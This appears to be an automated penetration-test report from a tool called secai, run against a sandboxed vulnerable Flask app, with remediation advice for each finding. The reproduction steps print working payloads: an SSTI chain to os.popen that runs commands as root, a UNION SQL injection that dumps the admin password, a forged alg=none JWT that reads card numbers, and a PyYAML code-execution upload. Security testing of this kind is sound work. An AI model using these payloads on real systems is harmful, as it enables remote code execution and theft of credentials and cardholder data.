# Dynamic security scan report

Probes are plain HTTP requests sent by secai itself inside an isolated, internet-less sandbox (not AI-authored code); findings below are judged from the REAL responses, with evidence.

- Confirmed findings: 4
- Unconfirmed leads (a hypothesis the model could not back with a real request or oracle; not a proven vulnerability): 0
- Entry points probed with no finding: 2
- Entry points not probed: 7
- Re-sent by the tool: 0 reproduced, 0 not reproduced (moved to unconfirmed leads), 0 not re-sendable (a request that writes is never sent twice)
- Quote specificity check: 0 specific, 0 non-discriminating (the quote also appears in responses the finding does not cite; moved to unconfirmed leads), 0 not compared (too few other responses)

## Findings
Proven: each cites a quote verified in a real response, or a deterministic oracle that confirmed it from requests code sent itself.
| ID | Severity | CWE | Entry point | Title | Scale | Confidence | PoE |
|---|---|---|---|---|---|---|---|
| D01 (template_expression_evaluated) | critical | CWE-94 | `404 error handler (every unmatched path, e.g. GET /<path>)` | Unauthenticated SSTI in the global 404 handler -&gt; Jinja sandbox escape -&gt; OS command execution as root | - | 0.97 | 4 |
| D02 (boolean_differential) | critical | CWE-89 | `POST /search` | SQL injection in /search allowing UNION extraction of user credentials (admin password) | - | 0.95 | 3 |
| D03 (sequential_idor) | high | CWE-347 | `GET /get/<cust_id>` | JWT signature not verified on /get/&lt;cust_id&gt;: any forged unsigned token reads other customers' records including full card numbers | - | 0.93 | 3 |
| D04 (unsafe_yaml_deserialization) | high | CWE-502 | `POST /yaml_hammer` | yaml.load() on an unauthenticated upload executes functions named in the YAML (insecure deserialization) | - | 0.85 | 2 |

### D01 - Unauthenticated SSTI in the global 404 handler -> Jinja sandbox escape -> OS command execution as root
`404 error handler (every unmatched path, e.g. GET /<path>)` · critical · CWE-94 · confidence 0.97 · PoE 4/4 · evidence: R18, R56, R57, R58, R59, R64, R65, R66, R68, R74, R75, R76, R60

**Reproduction:** No authentication at all:
1. GET /%7B%7B7*7%7D%7D -> the 404 page prints "http://target:5050/49", i.e. the URL is re-rendered through render_template_string (R18).
2. GET /%7B%7Bcycler%7D%7D -> "<class 'jinja2.utils.Cycler'>" confirming Jinja object access (R64); GET /%7B%7Blipsum.__globals__%5B%27os%27%5D%7D%7D -> "<module 'os' from '/usr/l..."> (R66).
3. GET /%7B%7Bconfig.__class__.__init__.__globals__%5B%27os%27%5D.uname()%7D%7D -> returns "('Linux', 'ceea03a75c99', '6.12.76-linuxkit', ...)" (R74).
4. GET /%7B%7Bconfig.__class__.__init__.__globals__%5B%27os%27%5D.popen(%27id%27).read()%7D%7D -> the page body contains "uid=0(root) gid=0(root) groups=0(root)" (R75): arbitrary shell command output rendered back to the unauthenticated client.
5. Side channel of the same flaw: GET /%7B%7Bconfig.items()%7D%7D dumps the Flask config including SECRET_KEY_HMAC 'secret', SECRET_KEY and the SQLALCHEMY_DATABASE_URI 'sqlite:///test.db' (R76).

**Remediation:** Never build a template from request.url. Return a static 404 template (or jsonify) and pass user data as template *variables*, not by string-formatting it into the template source. Run the app without an unauthenticated code path to os; keep secrets out of app.config debug output.

**Quoted evidence:** `http://target:5050/uid=0(root) gid=0(root) groups=0(root)`

**Proof-of-exploitation rationale:** Arbitrary command execution was actually achieved and its output read back (uid=0(root), uname) from an unauthenticated request, plus the app config/secrets were exfiltrated through the same sink.

**Counterevidence considered:** Checked whether the evaluation is only string formatting rather than Jinja: the control '{{204x347}}' was echoed literally while '{{204*347}}' returned 70788, and arithmetic/attribute access both resolve (R73, R74), so a real template engine is evaluating the path. Tried several common gadget chains first (cycler.__init__.__globals__.os.popen, lipsum.__globals__['os'].popen) which returned 500 because of a typo'd attribute, not a filter; the config-based chain works with no filtering, no auth check and no WAF on the 404 path.

### D02 - SQL injection in /search allowing UNION extraction of user credentials (admin password)
`POST /search` · critical · CWE-89 · confidence 0.95 · PoE 3/4 · evidence: R19, R20, R21, R22, R23, R24, R25, R26, R27, R28, R29, R30, R31, R52, R54

**Reproduction:** 1. GET the real token: POST /login {"username":"admin","password":"admin123"} (R03).
2. Baseline: POST /search with Authorization: <token> and {"search":"martineznorma"} returns that customer's row (R19).
3. Boolean differential: {"search":"martineznorma' AND '1'='1"} answers like the baseline while {"search":"martineznorma' AND '1'='2"} returns an empty result set, repeated 2/2 times -> the value is concatenated into SQL and interpreted.
4. UNION exfiltration: POST /search {"search":"x' UNION SELECT username, password, username FROM user--"} with the admin token returns [["admin","admin123","admin"]] (R52, reproduced R54): the application's own login credential is dumped through the API response, although the legitimate query only selects customer first_name/last_name/username.

**Remediation:** Use parameterised queries (db.session.execute(sqlalchemy.text('... WHERE username = :u'), {'u': search_term})) or the ORM (Customer.query.filter_by(username=search_term)) instead of '%' string formatting. Also stop returning raw exception text to clients.

**Quoted evidence:** `"admin123"`

**Proof-of-exploitation rationale:** Sensitive data (the admin account's password) was actually extracted from the database through the injection, beyond simple structural proof.

**Counterevidence considered:** The endpoint does require a valid, signature-checked token (no token -> 403 in the R19-R31 baseline set), so this is post-authentication; that does not clear it because the injected UNION reaches the separate `user` table which the route was never meant to expose, and the leaked password gives privilege escalation to the login route. Verified the extraction is genuine: the same payload returns the same row twice (R52, R54) and the row's values are not echoed from my input, they come from the database.

### D03 - JWT signature not verified on /get/<cust_id>: any forged unsigned token reads other customers' records including full card numbers
`GET /get/<cust_id>` · high · CWE-347 · confidence 0.93 · PoE 3/4 · evidence: R06, R07, R34, R35, R08, R09, R10, R11, R12, R13, R14, R15, R16, R17

**Reproduction:** 1. Control: GET /get/1 with no Authorization header -> 403 {"Error": "Not Authenticated!"} (R06), so a token is nominally required.
2. Forge a JWT with alg=none and no signature: header {"alg":"none","typ":"JWT"}, payload {"sub":"admin"}, i.e. eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.  (I never logged in for this - no credential was used.)
3. GET /get/3 with Authorization: <forged token> -> 200 with "cc_num": "3337073732822189", email hallrobert@gmail.com, id 3 (R07). Repeating with the same forged token on /get/4 (R34) and /get/5 (R35) returns "3112412767783729" and "4188137348925"; the sequential_idor oracle additionally read ids 1-5 with distinct 2xx bodies an anonymous request does not get (R08-R17).
4. Every record exposes cc_num, email, first name, last name and username for identities that are not the caller's.

**Remediation:** Verify the token properly on /get/<cust_id>: use the same verify_jwt() helper as /fetch/customer, i.e. jwt.decode(token, SECRET_KEY, algorithms=['HS256']) with signature and issuer/expiry required, and reject alg=none explicitly. Also enforce that the token's subject matches the requested cust_id.

**Quoted evidence:** `"cc_num": "3337073732822189"`

**Proof-of-exploitation rationale:** Real cardholder data (5 distinct credit-card numbers with e-mail/name) was read back using a self-minted token that was never authenticated.

**Counterevidence considered:** The route does perform *some* check (no header at all is rejected with 403, R06), so it is not fully open; but the check is decode(verify=False) - an unsigned alg=none token I minted myself passed, which no secure implementation would allow. My own run_oracle jwt_signature_not_verified came back not_confirmed because its canned token was rejected with a 500 at this endpoint (R32/R33); the manual forged token in R07/R34/R35 nevertheless returned 200 with full customer records, so the weakness is reproducible, and the manual evidence is what I report.

### D04 - yaml.load() on an unauthenticated upload executes functions named in the YAML (insecure deserialization)
`POST /yaml_hammer` · high · CWE-502 · confidence 0.85 · PoE 2/4 · evidence: R77, R78, R79, R80, R81, R82

**Reproduction:** No authentication is required. POST /yaml_hammer as multipart/form-data with a file part named 'file' whose content is a YAML document invoking a Python function via the standard PyYAML tag, e.g. a payload that calls os.system/sleep; the server saves the upload and passes the raw text to yaml.load(). A payload invoking sleep(3) made the response take ~3s longer than a same-shaped harmless payload, 2/2 times (oracle request ids R77-R82); the harmless control did not delay. json.dumps(ydata) is then rendered in view.html.

**Remediation:** Replace yaml.load(y) with yaml.safe_load(y) (and pin PyYAML >= 5). No unauthenticated upload route should deserialize arbitrary tags; validate the document structure before use.

**Proof-of-exploitation rationale:** Structural proof that attacker-chosen functions execute server-side (timing side effect) was obtained; no sensitive data was read out through this primitive.

**Counterevidence considered:** I did not manage to turn the executed primitive into file read/output (the route returns json.dumps of the loaded object, and PyYAML's python/object tags can only return inert representations of the constructed object), so the demonstrated impact is code execution of a side-effecting function rather than extracted data. Confirmed it is not a generic timing artefact: the oracle compares a same-shape harmless payload against the sleep payload and only the latter was delayed, twice.

## Static layer (source config / crypto / auth policy)
Facts of the target's own source or deployment config that no HTTP oracle can confirm from a response (secai/static_smells.py, deterministic - no model). Kept separate from the dynamically proven findings above; the black-box agent never reads this source.

| ID | CWE | File:line | Weakness |
|---|---|---|---|
| S01 | CWE-798 | `app/app.py:28` | Hard-coded framework secret key |
| S02 | CWE-307 | `app/app.py:135` | Login route with no brute-force throttling |
| S03 | CWE-327 | `app/app.py:141` | Password hashed with MD5 |
| S04 | CWE-307 | `app/app.py:151` | Login route with no brute-force throttling |
| S05 | CWE-307 | `app/app.py:171` | Login route with no brute-force throttling |

## Probed, no finding
`GET / - index/sitemap page renders the route list, no data exposed (R02)`, `GET /get/1 with no Authorization header - correctly rejected 403 'Not Authenticated!' (R06), used as the control for D03`

## Not probed
- POST /register/customer: mass assignment / new-credential creation could not be completed - the route raises a TypeError before inserting ('__init__() takes exactly 1 argument (7 given)') for every field shape tried, so the write path never succeeded and the issue is a broken endpoint plus verbose exception text, not a confirmed privilege escalation
- POST /register/user: whether an unauthenticated caller can create a login (and that md5 is used for the password hash) was not exercised with a real request
- POST /fetch/customer and POST /search: signature-checked with the real key, but the hard-coded HMAC key 'secret' leaked via SSTI was not used to forge a signed token against them
- GET /xxe and POST /xxe_uploader: only the oracle's XML-entity payloads were sent; a DOCX/zip-bomb or SSRF-through-Document style test was not attempted
- POST /login: brute-force/SQL-injection auth bypass at the login form was not tested
- /get/<cust_id>: whether a non-numeric/huge id causes an unhandled error or SQL error was not tested
- Route discovery: no wordlist run was performed - the route list came from the source (app/app.py) and the / sitemap, so the endpoint space is not independently confirmed exhaustive

## Coverage - what was checked and how it closed
The negative space behind "no finding": which risk was actually tested at each entry point, and why it didn't become a finding.

| Entry point | Risk area | Outcome | Evidence |
|---|---|---|---|
| `POST /yaml_hammer` | yaml.load deserialization / arbitrary object construction | needs_follow_up | demoted from no_issue_found: contradicts confirmed finding D04, which cites the same evidence (was: placeholder replaced below) |

## Exploration graph (agent mode only)
Built by code AFTER the scan, from records already verified elsewhere in this report (oracle calls, coverage rows, findings) - never from the model's own account of what it did. Idea from ARTEX's asset/exploration dual graph, see THIRD_PARTY_NOTICES.md.

```mermaid
flowchart LR
  subgraph EG["Exploration graph"]
    n0[fact: sequential_idor: the same session read 5 of 5 ids with]
    n1[fact: boolean_differential: the TRUE condition martineznorma]
    n2[/intent: jwt_forged_token_accepted: the real token was not ac/]
    n3[fact: unsafe_yaml_deserialization: a YAML payload that invok]
    n4[/intent: file_content_via_xml_entity: no external-entity docu/]
    n5[fact: template_expression_evaluated: 204347 came back as 707]
    n6[fact: unsafe_yaml_deserialization: a YAML payload that invok]
    n7[/intent: yaml.load deserialization / arbitrary object constru/]
    n8((finding: Unauthenticated SSTI in the global 404 handler - Ji))
    n9((finding: SQL injection in /search allowing UNION extraction ))
    n10((finding: JWT signature not verified on /get/cust_id: any for))
    n11((finding: yaml.load on an unauthenticated upload executes fun))
  end
  subgraph AG["Asset graph"]
    a0["admin"]
  end
  n5 --> n8
  n1 --> n9
  n0 --> n10
  n6 --> n11
```

**Declared but never anchored by anything code could verify:** `admin`

Full request log: `eval/results/2026-12-15/vfa_vf09fix_n3/run1/dynamic_scan/requests.log` (one JSON line per request).
